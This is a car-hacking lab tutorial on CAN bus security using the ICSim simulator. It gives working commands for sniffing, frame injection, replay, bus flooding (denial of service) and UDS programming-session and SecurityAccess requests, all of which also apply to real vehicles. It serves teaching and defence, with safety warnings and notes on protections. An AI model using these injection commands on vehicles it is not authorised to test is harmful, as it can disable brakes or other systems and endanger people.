# Car Hacking — CAN Bus — Lab

## Overview

Modern cars have 50-100+ ECUs (Electronic Control Units) communicating over CAN bus. There is no authentication on CAN — any ECU can send any message at any time. Physical access (OBD-II port) = full bus access. All labs against **your own vehicle or a CAN bus simulator**.

---

## 1. CAN Bus Fundamentals

```
Topology:   Two-wire differential bus (CAN High + CAN Low)
Speed:      125 kbps (low-speed, comfort), 500 kbps (high-speed, powertrain)
Termination: 120 ohm resistor at each end
Access:     OBD-II port (pins 6=CAN_H, 14=CAN_L), or directly at ECU connectors
```

### OBD-II Pinout (relevant pins)

```
Pin 4:  Chassis Ground
Pin 5:  Signal Ground
Pin 6:  CAN High (J-2284)
Pin 7:  K-Line (ISO 9141-2)
Pin 14: CAN Low (J-2284)
Pin 15: L-Line (ISO 9141-2)
Pin 16: Battery +12V
```

### CAN Frame Format (Standard 11-bit ID)

```
[ID: 11 bits] [RTR: 1] [IDE: 1] [r0: 1] [DLC: 4 bits] [Data: 0-8 bytes] [CRC: 15] [ACK]
```

---

## 2. Setting Up a CAN Interface

### Virtual CAN (for learning with ICSim — no hardware needed)

```bash
# Load kernel module
sudo modprobe vcan

# Create virtual CAN interface
sudo ip link add dev vcan0 type vcan
sudo ip link set vcan0 up

# Verify
ip link show vcan0
# Should show: vcan0: <NOARP,UP,LOWER_UP>

# Install CAN utilities
sudo apt install -y can-utils
```

### Physical CAN hardware (for real cars)

```bash
# Hardware options:
# - CANtact / CANable (USB-CAN, open-source) — ~$40
# - USB2CAN (cheap) — ~$20
# - MCP2515 + Arduino — ~$5 DIY
# - Macchina M2 (OBD-II development board)

# SocketCAN setup for real hardware (e.g., CANable/candleLight):
sudo slcand -o -s8 -t hw -S 500000 /dev/ttyACM0 can0
sudo ip link set can0 up

# For MCP2515 over SPI (Raspberry Pi):
sudo ip link set can0 type can bitrate 500000
sudo ip link set can0 up
```

---

## 3. ICSim — Instrument Cluster Simulator

ICSim is a virtual car dashboard you can attack. It creates a simulated CAN bus with speed, RPM, turn signals, doors, etc.

```bash
# Clone and build
git clone https://github.com/zombieCraig/ICSim.git
cd ICSim
make

# Start in one terminal: the instrument cluster
./icsim vcan0 &

# Start in another: the control panel (simulates driving)
./controls vcan0 &

# Now you have a simulated car:
#   - Speedometer
#   - Turn signals
#   - Door locks (open/close)
#   - RPM gauge

# The controls app sends CAN frames to update the cluster.
# You can read and inject your own frames in a third terminal.
```

### ICSim CAN IDs

```
0x244 - Speed (bytes 2-3: 16-bit speed * 0.01 km/h)
0x294 - Brake pedal / dashboard alerts
0x3BC - Turn signals (byte 0: 0x01 = indicator)
0x3C8 - RPM (bytes 2-3: 16-bit RPM)
0x0F2 - Steering angle
0x1A0 - Fuel level
0x1A4 - Engine status / gear position
0x1A6 - Door status (byte 0: 0x01 = driver, 0x02 = passenger)
0x1C8 - Brake pressure
0x1D0 - Ambient temp
```

### Attacking ICSim

```bash
# Sniff all traffic
candump vcan0

# Filter for specific IDs
candump vcan0,244:7FF   # Speed
candump vcan0,3C8:7FF   # RPM

# Set speed to 200 km/h (0x4E20 = 20000 / 0.01 = 200)
cansend vcan0 244#00004E20

# Set RPM to 8000 (0x1F40 = 8000)
cansend vcan0 3C8#00001F40

# Flash hazard lights
cansend vcan0 3BC#0100000000000000

# Continuous injection — spam speed value
cangen vcan0 -I 244 -D 00004E2000000000 -L 8 -g 100

# Kill the interface — flood with traffic
cangen vcan0 -g 0 -v  # Massive CAN DoS
```

### Replay attack with ICSim

```bash
# Record traffic during normal operation
candump -l vcan0 &
# Press lock/unlock on controls, drive around
kill %1

# Log is saved as candump-<timestamp>.log
# Find interesting frames
cat candump-*.log | cut -d'#' -f2 | sort -u

# Find door-related frames: press lock in controls, note changed IDs
# Replay the lock/unlock frame
cansend vcan0 FRAME_ID#DATA_FROM_LOG
```

---

## 4. Real CAN Bus Reconnaissance

### Sniff your car (parked, ignition on)

```bash
# Connect CAN adapter to OBD-II port
# Bring up interface
sudo ip link set can0 type can bitrate 500000
sudo ip link set can0 up

# Sniff all idle traffic
candump can0

# Cars generate traffic constantly even when parked:
# - Periodic heartbeat messages from ECUs
# - Keep-alive frames
# - Status updates (doors, alarm, battery)
```

### Map CAN IDs to physical actions

```bash
# Terminal 1: log baseline traffic
candump can0 > baseline.log &
PID=$!

# Terminal 2: perform an action
echo "Press the unlock button on your key fob NOW"
sleep 3

# Terminal 1: stop logging
kill $PID

# Compare with a second log taken during the action
# Look for frames that appear ONLY during the action
comm -13 <(sort baseline.log) <(sort action.log) | grep "can0" | awk '{print $3, $4}' | sort -u
```

### Common CAN IDs (varies wildly by make/model/year)

```
Manufacturer-specific — these are examples only, YOU must reverse engineer YOUR vehicle:

0x130 - Engine RPM
0x158 - Vehicle speed
0x200 - Brake switch / ABS status
0x215 - Accelerator pedal position
0x240 - Engine coolant temp
0x291 - Door lock control
0x292 - Window control
0x308 - Steering wheel controls
0x320 - ABS / traction control
0x420 - Instrument cluster
0x440 - Airbag / SRS
0x4F0 - Cruise control / ACC
0x5A0 - Transmission
0x7DF - OBD-II diagnostic request (broadcast)
0x7E8 - OBD-II diagnostic response (ECU #1)
```

---

## 5. CAN Bus Injection on Real Vehicles

### DANGER — read before proceeding

```bash
# Injecting frames on a moving vehicle can:
# - Disable brakes
# - Change steering
# - Deploy airbags
# - Permanently damage ECUs
# - Cause a car crash leading to injury or death

# NEVER inject on a vehicle that isn't:
# 1. YOUR OWN vehicle
# 2. Stationary, in park, on jack stands, wheels chocked
# 3. In a controlled environment

# For learning: use ICSim or a bench ECU setup
```

### Send frames

```bash
# cansend — single frame
cansend can0 7DF#0201050000000000

# cangen — continuous generation
cangen can0 -I 0x7DF -D 0201050000000000 -L 8 -g 100

# canplayer — replay recorded traffic
canplayer -I candump-2024-01-01_120000.log

# For safety, monitor the bus first with candump to understand ongoing traffic
# before injecting anything
```

### OBD-II diagnostic request (PID query)

```bash
# OBD-II uses CAN ID 0x7DF (broadcast) for requests
# ECU responds on 0x7E8 (ECU #1), 0x7E9, etc.

# Request vehicle speed (PID 0x0D)
cansend can0 7DF#02010D0000000000
# ECU responds on 0x7E8 with speed value

# Request engine RPM (PID 0x0C)
cansend can0 7DF#02010C0000000000

# Request coolant temp (PID 0x05)
cansend can0 7DF#0201050000000000

# Request VIN (PID 0x09, mode 0x09)
cansend can0 7DF#0209020000000000

# Read DTCs (Diagnostic Trouble Codes, mode 0x03)
cansend can0 7DF#0203000000000000

# Clear DTCs (mode 0x04)
cansend can0 7DF#0204000000000000
```

---

## 6. UDS (Unified Diagnostic Services)

UDS is the ISO 14229 diagnostic protocol layered on top of CAN. It's used by dealership tools to program ECUs, update firmware, and run diagnostics.

### UDS Service IDs

```
0x10 - DiagnosticSessionControl (default=0x01, programming=0x02, extended=0x03)
0x11 - ECUReset (hard=0x01, keyOffOn=0x02, soft=0x03)
0x22 - ReadDataByIdentifier
0x27 - SecurityAccess (requestSeed=0x01, sendKey=0x02)
0x28 - CommunicationControl
0x2E - WriteDataByIdentifier
0x2F - InputOutputControlByIdentifier
0x31 - RoutineControl (start=0x01, stop=0x02, requestResults=0x03)
0x34 - RequestDownload
0x35 - RequestUpload
0x36 - TransferData
0x37 - RequestTransferExit
0x3E - TesterPresent (keep diagnostic session alive)
0x85 - ControlDTCSetting (on=0x01, off=0x02)
```

### UDS over CAN frame format

```bash
# Request: [PCI] [SID] [Subfunction/Data...]
# Response: [PCI] [SID+0x40] [Data...]

# PCI (Protocol Control Info):
# Single frame: 0x0N where N = data length (bytes following)
# First frame: 0x1N NN where N N = total data length (12-bit)
# Consecutive: 0x2N where N = sequence number (0-F, wraps)
# Flow control: 0x30 00 00 (continue sending)

# Enter programming session (0x10 0x02)
cansend can0 7DF#0210020000000000

# Read VIN (DID 0xF190)
cansend can0 7DF#0322F19000000000

# Security Access — Request Seed (0x27 0x01)
cansend can0 7DF#0227010000000000
# Response contains seed value

# Send Key (0x27 0x02 + computed key)
# Key algorithm varies by manufacturer — often XOR with fixed key, or challenge-response
cansend can0 7DF#062702KEYBYTE1KEYBYTE2KEYBYTE3KEYBYTE400

# Request Upload (read firmware, SID 0x35)
# This varies by ECU — need to know memory layout
cansend can0 7DF#0235000000000000  # Placeholder — actual format is longer

# ECU Reset — hard reset (0x11 0x01)
cansend can0 7DF#0211010000000000
```

---

## 7. Lab Script (with ICSim)

```bash
#!/bin/bash
# Car hacking lab (CAN bus with ICSim simulator)

echo "========================================="
echo "Car Hacking (CAN Bus) Lab"
echo "========================================="
echo "WARNING: This lab uses ONLY a simulator."
echo "         Never inject on a real vehicle."
echo "========================================="

# 1. Check/install can-utils
echo -e "\n[1] Installing can-utils..."
sudo apt install -y can-utils 2>/dev/null

# 2. Setup virtual CAN
echo -e "\n[2] Setting up virtual CAN (vcan0)..."
sudo modprobe vcan 2>/dev/null
sudo ip link add dev vcan0 type vcan 2>/dev/null
sudo ip link set vcan0 up
echo "  vcan0: $(ip link show vcan0 2>/dev/null | grep -o 'state [A-Z_]*')"

# 3. Build ICSim
echo -e "\n[3] Checking ICSim..."
if [ ! -f ICSim/icsim ]; then
    git clone https://github.com/zombieCraig/ICSim.git 2>/dev/null
    make -C ICSim 2>/dev/null && echo "  ICSim built" || echo "  Install SDL2-dev: sudo apt install libsdl2-dev"
fi

# 4. Start ICSim in background
echo -e "\n[4] Starting ICSim (virtual dashboard)..."
if [ -f ICSim/icsim ]; then
    ./ICSim/icsim vcan0 &
    ICSIM_PID=$!
    sleep 1
    echo "  ICSim running (PID $ICSIM_PID)"

    # Start controls
    ./ICSim/controls vcan0 &
    CTRL_PID=$!
    echo "  Controls running (PID $CTRL_PID)"

    echo ""
    echo "  === ICSim Controls ==="
    echo "  Up/Down arrows  = Accelerate / Brake"
    echo "  Left/Right      = Turn signals"
    echo "  Shift+Left/Right = Door lock/unlock"
    echo "  Space           = Cruise control"
    echo "  ESC             = Exit"
    echo ""

    echo "  === Attacking from another terminal ==="
    echo "  Sniff:       candump vcan0"
    echo "  Speed 200:   cansend vcan0 244#00004E20"
    echo "  RPM 8000:    cansend vcan0 3C8#00001F40"
    echo "  Flood:       cangen vcan0 -g 0"
    echo ""
    echo "  Press Enter to stop simulator..."
    read
    kill $ICSIM_PID $CTRL_PID 2>/dev/null
else
    echo "  ICSim not available. Install dependencies:"
    echo "    sudo apt install libsdl2-dev libsdl2-ttf-dev"
fi

# 5. CAN tools reference
echo -e "\n[5] can-utils reference:"
echo "  candump can0           # Display all frames"
echo "  candump can0,244:7FF   # Filter by ID"
echo "  candump -l can0        # Log to file"
echo "  cansend can0 244#00112233AABBCCDD  # Send frame"
echo "  cangen can0 -I 244 -g 100          # Generate frames"
echo "  canplayer -I logfile.log           # Replay log"
echo "  cansniffer can0        # Interactive sniffer"
echo ""
echo "  candump -tz -x can0    # Timestamped + hex dump"

echo -e "\n[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `can-utils` (candump, cansend, cangen, canplayer, cansniffer) | Linux SocketCAN tools |
| `ICSim` | Instrument Cluster Simulator — virtual car for practice |
| `SocketCAN` | Linux kernel CAN subsystem (native CAN support) |
| `Kayak` | CAN bus analysis GUI (Java) |
| `OpenXC` | Ford open-source vehicle interface |
| `caringcaribou` | CAN bus security tool (discovery, fuzzing, replay) |
| `canalyse` | CAN bus reverse engineering tool |

---

## Defense & Security Notes

- **CAN bus has NO authentication** — any ECU on the bus can send any message
- **Physical access = compromise** — OBD-II port is legally mandated and inside the cabin
- **Gateway ECUs** separate powertrain (critical) from infotainment (non-critical) in modern cars
- **CAN-FD** (2018+) supports higher speeds and larger payloads but still no auth
- **SecOC** (Secure On-Board Communication) — AUTOSAR standard adding freshness values and MACs to CAN frames (slowly being adopted in 2022+ vehicles)
- **Hardware security modules (HSM)** inside ECUs verify firmware signatures at boot
- **Aftermarket remote start/tracking OBD-II dongles** are a major security risk — they sit on the CAN bus with cellular connectivity
- After this lab: build a basic CAN sniffer with MCP2515 and you'll understand why the CAN bus protocol has survived 40 years unchanged — it's cheap, it works, and security was never in the spec
